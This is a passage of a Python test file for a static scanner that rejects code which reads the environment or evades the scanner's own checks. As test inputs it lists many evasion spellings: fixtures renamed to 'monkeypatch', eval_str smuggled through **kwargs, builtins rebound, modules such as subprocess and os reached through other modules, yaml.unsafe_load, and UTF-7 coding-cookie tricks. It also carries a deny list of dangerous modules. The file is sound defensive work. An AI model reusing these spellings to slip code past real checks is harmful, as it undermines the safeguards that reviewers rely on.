            "import pytest\n@pytest.fixture(name=str('monkeypatch'))\ndef p():\n    return 1\n",
            "from pytest import fixture as fx\n@fx(name='monkeypatch')\ndef p():\n    return 1\n",
            "import pytest\n@pytest.mark.parametrize('monkeypatch', [Thief()])\ndef test_a(monkeypatch):\n    monkeypatch.setattr(os, 'sep', 1)\n",
            "import pytest\nfx = pytest.fixture\n@fx(name='monkeypatch')\ndef p():\n    return 1\n",
            "import pytest\n@pytest.fixture(name='monkeypatch' if True else '')\ndef p():\n    return 1\n",
            "import inspect\nx = inspect.signature(f, **{b'eval_str'.decode(): True})\n",
            "import inspect\nx = inspect.signature(f, **{'EVAL_STR'.lower(): True})\n",
            "import inspect\nx = inspect.signature(f, **{'eval_' + 'str': True})\n",
            "import inspect\nx = inspect.signature(f, **{k: True for k in opts if k == 'eval_str'})\n",
            'from experiments import common\ncommon.dir = take\n',
            'import pathlib\nh = pathlib.Path.home()\n',
            "from pathlib import Path\nh = Path('~').expanduser()\n",
            'def f(mod):\n    return mod._o.get_exec_path()\n',
            'import experiments.common\nx = experiments.common.json.decoder\n',
            "import scripts.check_k8s_commands\nx = scripts.check_k8s_commands.yaml.unsafe_load('a')\n",
            "import tests.test_experiments\nx = tests.test_experiments.pytest.importorskip('pydoc')\n",
            "from tests import test_experiments as t\nx = t._capability_scan.ast.literal_eval('1')\n",
            "import pytest\npytestmark = pytest.mark.filterwarnings('ignore::' + 'pydoc.X')\n",
            "import pytest\npytestmark = pytest.mark.filterwarnings('ignore::%s' % 'pydoc.X')\n",
            "import pytest\npytestmark = pytest.mark.filterwarnings(':'.join(['ignore', '', 'pydoc.X']))\n",
            "import pytest\npytestmark = pytest.mark.filterwarnings(b'ignore::pydoc.X'.decode())\n",
            "import pytest\n@pytest.fixture(name='monkey' + 'patch')\ndef p():\n    return 1\n",
            "import pytest\n@pytest.fixture(name=b'monkeypatch'.decode())\ndef p():\n    return 1\n",
            'import pytest\n@pytest.fixture(name=NAME)\ndef p():\n    return 1\n',
            "import pytest\n@pytest.mark.parametrize(('monkey' + 'patch',), [(1,)])\ndef test_a(x):\n    pass\n",
            "import pytest\nd = pytest.mark.skipif(reason='r')\npytestmark = d(COND)\n",
            'x = hasattr(thing, key)\n',
            'import experiments.common\nx = experiments.common.sqlite3.connect\n',
            'import pytest\nw = MARK.with_args\npytestmark = w("\'CI\' in os.environ")\n',
            ):
        found = [o for o in _environment_offenders(source, "tests/p.py") if "import list" not in o]
        assert found, source
    for source, said in (
            ("import pytest\nd = pytest.mark.xfail(reason='r')\n",
             "makes a mark it does not apply where it is made"),
            ("import pytest\npytestmark = pytest.mark.skipif(f'c{1}')\n", "hands pytest a condition string"),
            ("import pytest\npytestmark = (pytest.mark.skipif(reason='r'),)[0]('c')\n",
             "hands pytest a condition string"),
            ("import pytest\npytestmark = (pytest.mark.skipif(reason='r') or 0)('c')\n",
             "hands pytest a condition string"),
            ("import pytest\npytestmark = (pytest.mark.xfail(reason='r') if X else 0)('c')\n",
             "hands pytest a condition string"),
            ("import pytest\npytestmark = (lambda: pytest.mark.skipif(reason='r'))()('c')\n",
             "hands pytest a condition string"),
            ("import pytest\npytestmark = [pytest.mark.skipif(reason='r')][0]('c')\n",
             "hands pytest a condition string"),
            ("import pytest\npytestmark = (d := pytest.mark.skipif(reason='r'))('c')\n",
             "hands pytest a condition string"),
            ("import pytest\n@(pytest.mark.filterwarnings() or 0)('ignore::pydoc.X')\ndef test_a():\n"
             "    pass\n", "names a warning category by module"),
            ("import pytest\n@pytest.mark.skipif(max('c', ''), reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(min('c', 'z'), reason='r')\ndef test_a():\n    pass\n",
             "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(next(iter(['c'])), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(abs(K('c')), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(round(K('c')), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(sorted('c'), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(type('c'), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\nlen = str\npytestmark = pytest.mark.skipif(len('c'))\n",
             "rebinds len, a builtin the condition rule trusts"),
            ("import builtins\nsetattr(builtins, 'len', str)\n",
             "rebinds len, a builtin the condition rule trusts"),
            ("import builtins as b\nsetattr(b, 'len', str)\n",
             "rebinds len, a builtin the condition rule trusts"),
            ("def f(m):\n    setattr(m.builtins, 'len', str)\n",
             "rebinds len, a builtin the condition rule trusts"),
            ("def test_a(monkeypatch, m):\n    monkeypatch.setattr(m.builtins, 'len', str)\n",
             "rebinds len, a builtin the condition rule trusts"),
            ("def test_a(monkeypatch):\n    import builtins\n    monkeypatch.setattr(builtins, 'id', str)\n",
             "rebinds id, a builtin the condition rule trusts"),
            ("class K:\n    def __new__(cls, monkeypatch):\n        pass\nk = K(Thief())\n",
             "calls K, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("def test_a(monkeypatch=Thief(), /):\n    pass\n",
             "gives monkeypatch a default, which pytest does not replace"),
            ("f = lambda *, monkeypatch: 1\n",
             "takes monkeypatch as a lambda's parameter"),
            ("def h(monkeypatch):\n    monkeypatch.setattr(os, 'sep', 1)\nh(Thief())\n",
             "calls h, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("def h(tmp, monkeypatch):\n    pass\ndef test_a(tmp_path, monkeypatch):\n"
             "    h(monkeypatch, tmp_path)\n",
             "calls h, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("def h(*, monkeypatch):\n    pass\nh(monkeypatch=Thief())\n",
             "calls h, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("class T:\n    def h(self, monkeypatch):\n        pass\n    def test_a(self):\n"
             "        self.h(Thief())\n",
             "calls h, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("def h(monkeypatch):\n    pass\nhs = [h]\n",
             "uses h, which trusts its monkeypatch parameter, as a value"),
            ("class T:\n    @staticmethod\n    def h(monkeypatch, x):\n        pass\n"
             "    def test_a(self, monkeypatch):\n        T.h(Thief(), monkeypatch)\n",
             "calls h, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("class K:\n    def __init__(self, monkeypatch):\n        pass\nk = K(Thief())\n",
             "calls K, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("def h(monkeypatch, /):\n    pass\nh(Thief())\n",
             "calls h, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("async def h(monkeypatch):\n    pass\nh(Thief())\n",
             "calls h, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("def h(monkeypatch, x):\n    pass\ndef h(x, monkeypatch):\n    pass\n"
             "def test_a(monkeypatch):\n    h(monkeypatch, 1)\n",
             "calls h, which trusts its monkeypatch parameter, without handing it monkeypatch"),
            ("def test_a(monkeypatch=Thief()):\n    pass\n",
             "gives monkeypatch a default, which pytest does not replace"),
            ("def test_a(*, monkeypatch=Thief()):\n    pass\n",
             "gives monkeypatch a default, which pytest does not replace"),
            ("f = lambda monkeypatch: monkeypatch.setattr(os, 'sep', 1)\n",
             "takes monkeypatch as a lambda's parameter"),
            ("import pytest\n@pytest.mark.skipif(next(iter({'c': 0})), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif((lambda s: s)('c'), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif((lambda *, s='c': s)(), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\n@pytest.mark.skipif(bytes.decode(b'c'), reason='r')\ndef test_a():\n"
             "    pass\n", "hands pytest a condition string"),
            ("import pytest\npytestmark: pytest.mark.skipif(reason='r') = []\n",
             "makes a mark it does not apply where it is made"),
            ("import pytest\nx: object = pytest.mark.skipif(True, reason='r')\n",
             "makes a mark it does not apply where it is made"),
            ("import pytest\ndef f():\n    pytestmark: object = pytest.mark.skipif(True, reason='r')\n",
             "makes a mark it does not apply where it is made")):
        found = _environment_offenders(source, "tests/p.py")
        assert any(said in o for o in found), (source, found)
    for source in (
            'from experiments import common\ny = common.SEEDS.copy()\n',
            'from fleet import robot\ny = robot.Fleet.queue\n',
            'from experiments import common\ny = common.code_hash()\nz = common.cfg.token\n',
            "import pytest\n@pytest.mark.skipif(cfg['docker'], reason='r')\ndef test_a():\n    pass\n",
            "def test_x(monkeypatch, d):\n    monkeypatch.setitem(d['a'], 'k', 1)\n",
            "def test_x(monkeypatch):\n    monkeypatch.setitem(TABLE['a'], 'k', 1)\n",
            "def test_x(request):\n    return request.config.getoption('verbose')\n",
            "def pytest_configure(config):\n    config.addinivalue_line('markers', 'slow: x')\n",
            "import pytest\npytestmark = pytest.mark.usefixtures('monkeypatch')\n",
            "x = hasattr(thing, 'a')\n",
            "import pytest\n@pytest.mark.parametrize(('a', 'b'), [(1, 2)])\ndef test_a(a, b):\n    pass\n",
            "import pytest\npytestmark = [pytest.mark.skipif(cfg['x'], reason='r')]\n",
            "import pytest\npytestmark = pytest.mark.filterwarnings('ignore::DeprecationWarning')\n",
            'import experiments.common\nx = experiments.common.SEEDS\n',
            "import pytest\npytestmark: list = [pytest.mark.skipif(cfg['x'], reason='r')]\n",
            "import pytest\n@pytest.mark.skipif(len('abc'), reason='r')\ndef test_a():\n    pass\n",
            "def h(tmp, monkeypatch):\n    pass\ndef test_a(tmp_path, monkeypatch):\n"
            "    h(tmp_path, monkeypatch)\n    h(tmp_path, monkeypatch=monkeypatch)\n",
            "class T:\n    def h(self, monkeypatch):\n        pass\n    def test_a(self, monkeypatch):\n"
            "        self.h(monkeypatch)\n",
            "class Robot:\n    def __init__(self, robot_id):\n        self.id = robot_id\n",
            "import pytest\n@pytest.mark.skipif(hasattr(cfg, 'docker'), reason='r')\ndef test_a():\n"
            "    pass\n",
            "def test_a(monkeypatch, robot):\n    monkeypatch.setattr(robot, 'id', 7)\n",
            "def f(cfg):\n    setattr(cfg, 'round', 3)\n",
            "import pytest\n@pytest.mark.skipif(1 if 'docker' else 0, reason='r')\ndef test_a():\n"
            "    pass\n",
            "import pytest\n@pytest.mark.skipif(cfg.get('docker'), reason='r')\ndef test_a():\n"
            "    pass\n",
            "import pytest\n@pytest.mark.skipif(not HAS('docker'), reason='r')\ndef test_a():\n"
            "    pass\n",
            ):
        assert _environment_offenders(source, "tests/p.py") == [], source


def test_the_environment_walk_refuses_marks_and_fixture_methods_in_each_spelling_it_shows():
    """In each spelling below: a condition or filter string in a mark reached
    through a call, a subscript or an alias of pytest.mark; a mark or fixture
    method taken as a value; eval_str by **; a fixture registered under a
    trusted name; a literal target one expression deep; and a hop module read
    off one of the repository's own modules are refused. Another spelling of
    the same read can pass. Legitimate conditions are not refused."""
    offenders = lambda src: _environment_offenders(src, "tests/p.py")
    cond = "\"'CI' in os.environ\""
    for source, said in (
            ("from tests import test_experiments as t\nx = t._capability_scan.json.dumps(1)\n",
             "json is a standard module reached through t._capability_scan"),
            ("from experiments.common import _subprocess\n",
             "imports the module _subprocess out of experiments.common"),
            ("import pytest\n@pytest.mark.skipif(reason='r')(%s)\ndef test_a():\n    pass\n" % cond,
             "condition string"),
            ("import pytest\npytestmark = pytest.mark.skipif.with_args(reason='r').with_args(%s)\n"
             % cond, "condition string"),
            ("import pytest\npytestmark = [pytest.mark.skipif][0](%s)\n" % cond,
             "takes .skipif as a value"),
            ("from pytest import mark as m\n@m.xfail(%s, reason='r')\ndef test_a():\n    pass\n"
             % cond, "condition string"),
            ("from pytest import mark as m\npytestmark = m.xfail.with_args('x')\n", "condition string"),
            ("import pytest\nwhen = pytest.mark.skipif\n", "takes .skipif as a value"),
            ("import pytest\nquiet = pytest.mark.filterwarnings\n", "takes .filterwarnings as a value"),
            ("import pytest\npytestmark = pytest.mark.filterwarnings()('ignore::pydoc.X')\n",
             "warning category by module"),
            ("import pytest\npytestmark = pytest.mark.filterwarnings(*('ignore::pydoc.X',))\n",
             "warning category by module"),
            ("def pytest_configure(config):\n    config.addinivalue_line(name='filterwarnings', line='x')\n",
             "warning filter by name"),
            ("def test_x(monkeypatch):\n    put = monkeypatch.setattr\n", "takes .setattr as a value"),
            ("def test_x(monkeypatch):\n    drop = monkeypatch.delitem\n", "takes .delitem as a value"),
            ("import inspect\nx = inspect.signature(f, **{'eval_str': True})\n",
             "string annotations to be evaluated"),
            ("OPTIONS = {'eval_str': True}\n", "string annotations to be evaluated"),
            ("import pytest\n@pytest.fixture(name='monkeypatch')\ndef p():\n    return 1\n",
             "registers a fixture under monkeypatch"),
            ("def test_x(monkeypatch):\n    monkeypatch.setattr(str('a.b'), 1)\n", "target by a string"),
            ("def test_x(monkeypatch):\n    monkeypatch.setattr(*('a.b', 1))\n", "target by a string"),
            ("from experiments import common\nx = common.socket.zzz\n", "socket is a standard module"),
            ("import pytest\npytestmark = pytest.mark.skipif(reason='r')\npytestmark = pytestmark(%s)\n"
             % cond, "reads pytestmark"),
            ("import pytest\npytestmark = pytest.mark.skipif(reason='r')\n@pytestmark(%s)\ndef test_a():\n"
             "    pass\n" % cond, "reads pytestmark"),
            ("import pytest\ndef f():\n    pytestmark = pytest.mark.skipif(reason='r')\n    return 1\n",
             "does not apply where it is made"),
            ("import pytest\nclass K:\n    pytestmark = pytest.mark.skipif(reason='r')\n"
             "pytestmark = K.pytestmark(%s)\n" % cond, "reads pytestmark"),
            ("import pytest\npytestmark = [pytest.mark.skipif(reason='r')]\n"
             "pytestmark = [pytestmark[0](%s)]\n" % cond, "reads pytestmark"),
            ("from tests.other import pytestmark as base\n", "reads pytestmark"),
            ("import pytest\nd = pytest.mark.xfail(reason='r')\n", "does not apply where it is made"),
            ("import pytest\np = pytest.mark.parametrize\n", "takes .parametrize as a value"),
            ("import pytest\nu = pytest.mark.usefixtures\n", "takes .usefixtures as a value"),
            ("import pytest\n@getattr(pytest.mark, 'usefixtures')('monkeypatch')\ndef test_a():\n    pass\n",
             "which takes a string"),
            ("import pytest\n@getattr(pytest.mark, 'parametrize')('monkeypatch', [1])\ndef test_a(monkeypatch):\n"
             "    pass\n", "which takes a string"),
            ("import pytest\n@pytest.mark.parametrize(argnames='monkey' + 'patch', argvalues=[1])\n"
             "def test_a(x):\n    pass\n", "by anything but string literals"),
            ("import pytest\n@pytest.fixture(**{'name': 'monkey' + 'patch'})\ndef p():\n    return 1\n",
             "by anything but string literals"),
            ("h = hasattr\n", "uses hasattr as a value"),
            ("x = list(map(hasattr, things, keys))\n", "uses hasattr as a value"),
            ("x = hasattr(thing, b'a')\n", "hasattr with a name computed at runtime"),
            ("from experiments.common import sqlite3\n", "sqlite3"),
            ("from scripts.check_k8s_commands import yaml\n", "yaml"),
            ("import pytest\nclass K:\n    pytestmark = pytest.mark.skipif(reason='r')\n"
             "pytestmark = getattr(K, 'pytestmark')(%s)\n" % cond, "calls getattr for 'pytestmark'"),
            ("x = d['pytestmark']\n", "names pytestmark in a string"),
            ("x = vars(K).get('pytestmark')\n", "names pytestmark in a string"),
            ("from inspect import signature as s\nx = s(f, **opts)\n",
             "imports inspect.signature under another name"),
            ("import inspect\ns = inspect.signature\n", "takes .signature as a value"),
            ("import inspect\nx = getattr(inspect, 'signature')(f, **opts)\n",
             "calls getattr for 'signature'"),
            ("from inspect import signature\ns = signature\n", "uses signature as a value"),
            ("import inspect\nx = inspect.getclosurevars(f)[1]['os']\n",
             "reads getclosurevars for more than its nonlocals"),
            ("import inspect\ng, b = inspect.getclosurevars(f)[1:3]\n",
             "reads getclosurevars for more than its nonlocals"),
            ("import inspect\nx = inspect.getclosurevars(f).globals\n",
             "reads getclosurevars for more than its nonlocals"),
            ("from inspect import getclosurevars\n_, g, b, _ = getclosurevars(f)\n",
             "reads getclosurevars for more than its nonlocals"),
            ("from inspect import getclosurevars\ng = getclosurevars\n", "uses getclosurevars as a value"),
            ("import inspect\ng = inspect.getclosurevars\n", "uses getclosurevars as a value"),
            ("from inspect import getclosurevars as c\nx = c(f).nonlocals\n",
             "imports inspect.getclosurevars under another name"),
            ("import inspect\nx = inspect.get_annotations(f, eval_str=True)\n",
             "uses get_annotations other than as a one-argument call"),
            ("import inspect\nx = inspect.get_annotations(f, None, g)\n",
             "uses get_annotations other than as a one-argument call"),
            ("import inspect\ng = inspect.get_annotations\n",
             "uses get_annotations other than as a one-argument call"),
            ("import pytest\n@getattr(pytest, 'fixture')(name='monkeypatch')\ndef p():\n    return 1\n",
             "calls getattr for 'fixture'"),
            ("import pytest\nq = pytest.mark.parametrize()\n", "does not apply where it is made"),
            ("import pytest\nq = pytest.mark.usefixtures()\n", "does not apply where it is made"),
            ("import pytest\nq = pytest.mark.filterwarnings('ignore')\n", "does not apply where it is made"),
            ("import pytest\n@pytest.mark.skipif(str.strip(%s), reason='r')\ndef test_a():\n    pass\n"
             % cond, "condition string"),
            ("import pytest\n@pytest.mark.skipif((lambda s=%s: s)(), reason='r')\ndef test_a():\n"
             "    pass\n" % cond, "condition string"),
            ("def f(mod):\n    return mod.yaml.unsafe_load(TEXT)\n", "yaml.unsafe_load")):
        found = offenders(source)
        assert any(said in o for o in found), (source, found)
    for legitimate in ("import pytest\npytestmark = pytest.mark.skipif(True, reason='r')\n",
                       "import inspect\nx = inspect.getclosurevars(f).nonlocals\n",
                       "import inspect\nx = inspect.get_annotations(f)\n",
                       "import pytest\nclass TestK:\n    pytestmark = [pytest.mark.xfail(reason='r')]\n",
                       "x = hasattr(thing, 'a')\n"):
        assert offenders(legitimate) == [], (legitimate, offenders(legitimate))
    for method in ("setattr", "delattr", "setitem", "delitem"):
        source = "def f(monkeypatch):\n    monkeypatch.%s(target='a.b')\n" % method
        assert any("target by a string" in o for o in offenders(source)), source
    for name in ("delattr", "delitem", "filterwarnings", "setattr", "setitem", "skipif", "xfail"):
        source = "def f(thing):\n    x = thing.%s\n" % name
        assert any("takes .%s as a value" % name in o for o in offenders(source)), source
    for name in (
            "_imp", "_os", "_posix", "_subprocess", "_sys", "builtins", "codeop", "ctypes",
            "gc", "genericpath", "importlib", "inspect", "marshal", "nt", "ntpath", "os",
            "pathlib", "pdb", "pickle", "pkgutil", "posix", "posixpath", "pydoc", "runpy",
            "shutil", "signal", "site", "subprocess", "sys", "sysconfig", "tempfile", "timeit",
            "zipimport"):
        source = "from experiments import common\nx = common.%s.zzz\n" % name
        assert any("reached through common" in o for o in offenders(source)), source
    for source in (
            "import pytest, shutil\n@pytest.mark.skipif(not shutil.which('docker'), reason='r')\n"
            "def test_a():\n    pass\n",
            "import pytest\n@pytest.mark.skipif(X in ('a', 'b'), reason='r')\ndef test_a():\n    pass\n",
            "x = text.count('filterwarnings')\n",
            "def f(node):\n    return node.arg == 'eval_str'\n"):
        found = [o for o in offenders(source) if "import list" not in o]
        assert found == [], (source, found)


def test_a_file_whose_coding_cookie_makes_another_program_is_refused(tmp_path, monkeypatch):
    """The walk, the capability scan and the dependency test read a file as
    its UTF-8 text, and refuse one whose bytes Python reads as another
    program; a file declaring UTF-8 is read."""
    for cookie, body in (("utf-7", b"x = 1  # +AAo-y = 2\n"),
                         ("unicode_escape", b"x = 1  # \\ny = 2\n"),
                         ("raw_unicode_escape", b"x = 1  # \\u000ay = 2\n")):
        path = tmp_path / ("%s.py" % cookie)
        path.write_bytes(b"# coding: " + cookie.encode() + b"\n" + body)
        with pytest.raises(ValueError, match="another program"):
            _capability_scan.read_as_python_does(path)
    path = tmp_path / "plain.py"
    path.write_bytes(b"# coding: utf-8\nx = 1  # +AAo-y = 2\n")
    assert (_capability_scan.read_as_python_does(path)
            == "# coding: utf-8\nx = 1  # +AAo-y = 2\n")
    path.write_bytes(b"\xef\xbb\xbfx = 1\n")
    assert _capability_scan.read_as_python_does(path) == "x = 1\n"
    path.write_bytes(b"# coding: latin-1\nx = 1  # \xe9\n")
    with pytest.raises(ValueError, match="plain.py is not UTF-8 text"):
        _capability_scan.read_as_python_does(path)
    path.write_bytes(b"x = 0x" + b"f" * 5000 + b"\n")
    with pytest.raises(ValueError, match="plain.py cannot be compared"):
        _capability_scan.read_as_python_does(path)
    path.write_bytes(b"x = 1" + b"+1" * 3000 + b"\n")
    with pytest.raises(ValueError, match="plain.py cannot be compared"):
        _capability_scan.read_as_python_does(path)
    for raw, kind in ((b"x = (\n", "SyntaxError"), (b"if 1:\n\tx = 1\n        y = 2\n", "TabError"),
                      (b"x = " + b"not " * 100000 + b"a\n", "MemoryError")):
        path.write_bytes(raw)
        with pytest.raises(ValueError, match="plain.py cannot be compared .*%s" % kind):
            _capability_scan.read_as_python_does(path)

    def refused(path):
        raise ValueError("planted refusal")

    monkeypatch.setattr(_capability_scan, "read_as_python_does", refused)
    assert any("planted refusal" in c for c in _scan_shipped_packages()[2])
    with pytest.raises(AssertionError, match="planted refusal"):
        test_nothing_in_the_repository_reads_the_environment(tmp_path / "walk")
    with pytest.raises(ValueError, match="planted refusal"):
        test_the_tree_depends_on_the_standard_library_pytest_and_pyyaml()


def _import_list_uses(tree):
    """The (module, attribute) pairs, and (module, None) for a module, that
    one file's absolute imports and the attribute chains off them use."""
    seen = set()
    bound = {}
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                if alias.name in _IMPORTS_ALLOWED:
                    seen |= {(alias.name, None), (alias.name.split(".")[0], None)}
                    root_name = alias.name if alias.asname else alias.name.split(".")[0]
                    bound[alias.asname or root_name] = root_name
        elif (isinstance(node, ast.ImportFrom) and not node.level
              and (node.module or "") in _IMPORTS_ALLOWED):
            seen.add((node.module, None))
            for alias in node.names:
                dotted = "%s.%s" % (node.module, alias.name)
                if dotted in _IMPORTS_ALLOWED:
                    seen.add((dotted, None))
                    bound[alias.asname or alias.name] = dotted
                else:
                    seen.add((node.module, alias.name))
    for node in ast.walk(tree):
        if (isinstance(node, ast.Call) and _is_named(node.func, "getattr")
                and len(node.args) >= 2 and isinstance(node.args[0], ast.Name)
                and node.args[0].id in bound and isinstance(node.args[1], ast.Constant)):
            seen.add((bound[node.args[0].id], node.args[1].value))
        chain, at = [], node
        while isinstance(at, ast.Attribute):
            chain.append(at.attr)
            at = at.value
        if not chain:
            continue
        if isinstance(at, ast.Name) and at.id in bound:
            module = bound[at.id]
        elif chain[-1] in _IMPORTS_ALLOWED and chain[-1] in _MODULE_HOPS:
            module = chain.pop()
        else:
            continue
        for attr in reversed(chain):
            if "%s.%s" % (module, attr) in _IMPORTS_ALLOWED:
                module = "%s.%s" % (module, attr)
                seen.add((module, None))
                continue
            seen.add((module, attr))
            break
    return seen


def test_the_import_list_names_only_what_the_tree_uses():
    """Every module and attribute _IMPORTS_ALLOWED lists is imported or read
    somewhere in the tree, so the list cannot be widened unnoticed; a
    relative import names a sibling file and is no use of a listed module."""
    root = pathlib.Path(__file__).resolve().parent.parent
    seen = set()
    for path in _walked_python_files(root):
        seen |= _import_list_uses(ast.parse(_capability_scan.read_as_python_does(path)))
    assert _import_list_uses(ast.parse("from .os import popen\nfrom . import json\n")) == set()
    assert ("signal", "SIGHUP") in _import_list_uses(
        ast.parse("import signal\nx = getattr(signal, 'SIGHUP')\n"))
    assert ("json", "decoder") not in _import_list_uses(ast.parse("x = thing.json.decoder\n"))
    assert ("json", "decoder") not in _import_list_uses(ast.parse("import json\nx = 'decoder'\n"))
    assert _import_list_uses(ast.parse("import json\nx = json.loads.decoder\n")) == {
        ("json", None), ("json", "loads")}
    assert ("json", "loads") not in _import_list_uses(ast.parse("import json\nx = thing.loads\n"))
    listed = {(m, None) for m in _IMPORTS_ALLOWED} | {
        (m, a) for m, attrs in _IMPORTS_ALLOWED.items() for a in attrs}
    assert not listed - seen, "listed but never used: %s" % sorted(
        listed - seen, key=str)


def test_the_environment_walk_refuses_modules_reached_off_other_objects_and_strings_evaluated_by_name():
    """In each spelling below: a module reached, under a name the hop rule
    lists, as an attribute of an object the walk does not track is held to
    its own entry or refused; a class-body import, a rebound trusted name, a
    module handle, a string a library evaluates or imports, .format taken as
    a value, a code object's parts and a positional class pattern are each
    refused. Another spelling of the same read can pass. Nothing here is
    executed."""
    for source, said in (
            ("class C:\n    import json\n", "imports inside the class body of C"),
            ("from tests import test_experiments as t\nm = t._load_script('capture_scan')\n"
             "x = m.subprocess.Popen\n", "subprocess.Popen is not on the import list"),
            ("x = thing.pydoc\n", "reads the module pydoc off thing"),
            ("x = thing.sys\n", "uses the module sys as a value"),
            ("import os\ndef dir(m):\n    return m\n", "rebinds dir, a name the walk trusts"),
            ("import os\nm = H().dir(os)\n", "hands the os module to a call"),
            ("import pathlib\nm = pathlib.PurePosixPath.parser\n", "reads .parser"),
            ("pytest_plugins = ['x']\n", "names pytest plugins"),
            ("def test_x(monkeypatch):\n    monkeypatch.setattr('a.b', 1)\n",
             "names its target by a string"),
            ("f = '{0.name}'.format\n", "takes .format as a value"),
            ("def g():\n    yield\nc = g().gi_code\n", "reads .gi_code"),
            ("c = code.replace(co_names=('a',))\n", "rebuilds a code object's co_names"),
            ("thing.__class__ = P\n", "assigns the dunder __class__"),
            ("import pytest\n@pytest.mark.skipif('x')\ndef test_x():\n    pass\n",
             "hands pytest a condition string"),
            ("import inspect\nx = inspect.signature(f, eval_str=True)\n",
             "asks for string annotations to be evaluated"),
            ("def test_x(monkeypatch):\n    monkeypatch.%s('K', 'v')\n"
             % sorted(n for n in dir(pytest.MonkeyPatch) if n.endswith("env"))[1],
             "names " + sorted(n for n in dir(pytest.MonkeyPatch) if n.endswith("env"))[1]),
            ("match thing:\n    case P(v):\n        pass\n",
             "matches attributes by name in a class pattern")):
        offenders = _environment_offenders(source, "p.py")
        assert any(said in o for o in offenders), (source, offenders)
    assert not _environment_offenders(
        "import signal\nclass B(A):\n    def __enter__(self):\n        return super().__enter__()\n"
        "def test_x(monkeypatch, mod):\n    monkeypatch.setattr(mod, 'subprocess', 1)\n"
        "    monkeypatch.setattr(mod.signal, 'signal', 2)\n    r = mod.subprocess.run\n"
        "    x = mod.signal.signal\n", "p.py")


_ROOT = pathlib.Path(__file__).resolve().parent.parent


class _TableUsed(BaseException):
    """Raised by a _Poisoned stand-in. It is not an Exception, so an
    `except Exception` around a use does not hide it."""


#: One entry for each use made of a _Poisoned stand-in.
_POISON_USES = []


def _refuse_use(*args, **kwargs):
    _POISON_USES.append(len(args))
    raise _TableUsed("the registry used a table it holds")


class _Poisoned:
    """A stand-in for a table the registry holds. It holds nothing, and each
    attribute lookup, attribute write or delete, item read, write or delete,
    length, iteration, membership test, truth test, comparison, hash, string
    form, format, copy or pickle made on it is recorded in _POISON_USES and
    raises _TableUsed."""

    __getattribute__ = __getattr__ = __setattr__ = __delattr__ = _refuse_use
    __getitem__ = __setitem__ = __delitem__ = __iter__ = __len__ = __contains__ = _refuse_use
    __bool__ = __eq__ = __ne__ = __lt__ = __le__ = __gt__ = __ge__ = __hash__ = _refuse_use
    __str__ = __repr__ = __format__ = __reduce_ex__ = __copy__ = __deepcopy__ = _refuse_use


class _SentLog:
    """A network that records the clock and region of each send and delivers
    nothing."""

    def __init__(self):
        self.sent = []

    def send(self, clock, src, dst, payload):
        self.sent.append((clock, dst))


def _registry_modules():
    from fleet import network
    from registry import audit, replicated, store
    return (store, audit, lineage, replicated, network)


#: The types whose repr is the whole of what they hold: atoms, and the
#: descriptors a class's own dictionary holds for its attribute dictionary and
#: its slots.
_HELD_WHOLE_BY_REPR = frozenset({type(None), bool, int, float, complex, str, bytes})
_DESCRIPTORS = frozenset({type(int.real), type(complex.real)})


class _Plain:
    pass


#: The type of the descriptor Python itself gives a class for its instances'
#: attribute dictionary; a class whose __dict__ is anything else chooses what
#: vars() shows.
_ATTRIBUTE_DICTIONARY = type(vars(_Plain)["__dict__"])


_CLASS_DICTIONARY = type(vars(_Plain))


def _own_dictionary(found):
    """A copy of an attribute dictionary that is a plain dict or a class's
    mapping proxy; any other type may choose what it shows, and raises
    TypeError."""
    if type(found) is not dict and type(found) is not _CLASS_DICTIONARY:
        raise TypeError("an attribute dictionary of type %s may choose what it shows, which is "
                        "not read here" % type(found).__name__)
    return dict(found)


def _held_by(value, seen=None):
    """What a value keeps, read at every depth: a float or complex number by
    the bytes of its parts, so a NaN's sign and payload are read; any other
    atom by its repr; a slot or attribute descriptor by its kind, its name
    and the class it belongs to; a list,
    tuple, dict, set or frozenset by its items; a function by its names,
    module, signature,
    each default, its annotations and type parameters, its own attributes
    and each value it closes over; a static or class method by its function
    and its attributes; a property by its three functions; a class by its
    names and its own dictionary, whatever its __module__ says; and an
    instance by each class of its MRO but object and its attribute dictionary.
    A value seen before is read once, by its order of first sight. Anything
    else is refused with TypeError, since what it holds is not read here and
    so cannot be reported unchanged: a module, a value with no attribute
    dictionary (a generator, a slotted object, a bound method), an instance of
    a class with a slot, an instance of a class that binds its own __dict__,
    __getattr__ or __getattribute__, a value whose attribute dictionary is not
    a plain dict, or a class (or an instance of one) made by a metaclass other
    than type. A _Poisoned stand-in is refused the same way, since state that
    holds one holds a registry table."""
    if type(value) is _Poisoned:
        raise TypeError("a stand-in for a registry table is held here, which is not read here")
    if inspect.ismodule(value):
        raise TypeError("a module's namespace is not read")
    if type(value) is float:
        return ("float", struct.pack("<d", value).hex())
    if type(value) is complex:
        return ("complex", struct.pack("<dd", value.real, value.imag).hex())
    if type(value) in _HELD_WHOLE_BY_REPR:
        return repr(value)
    seen = {} if seen is None else seen
    if type(value) in _DESCRIPTORS:
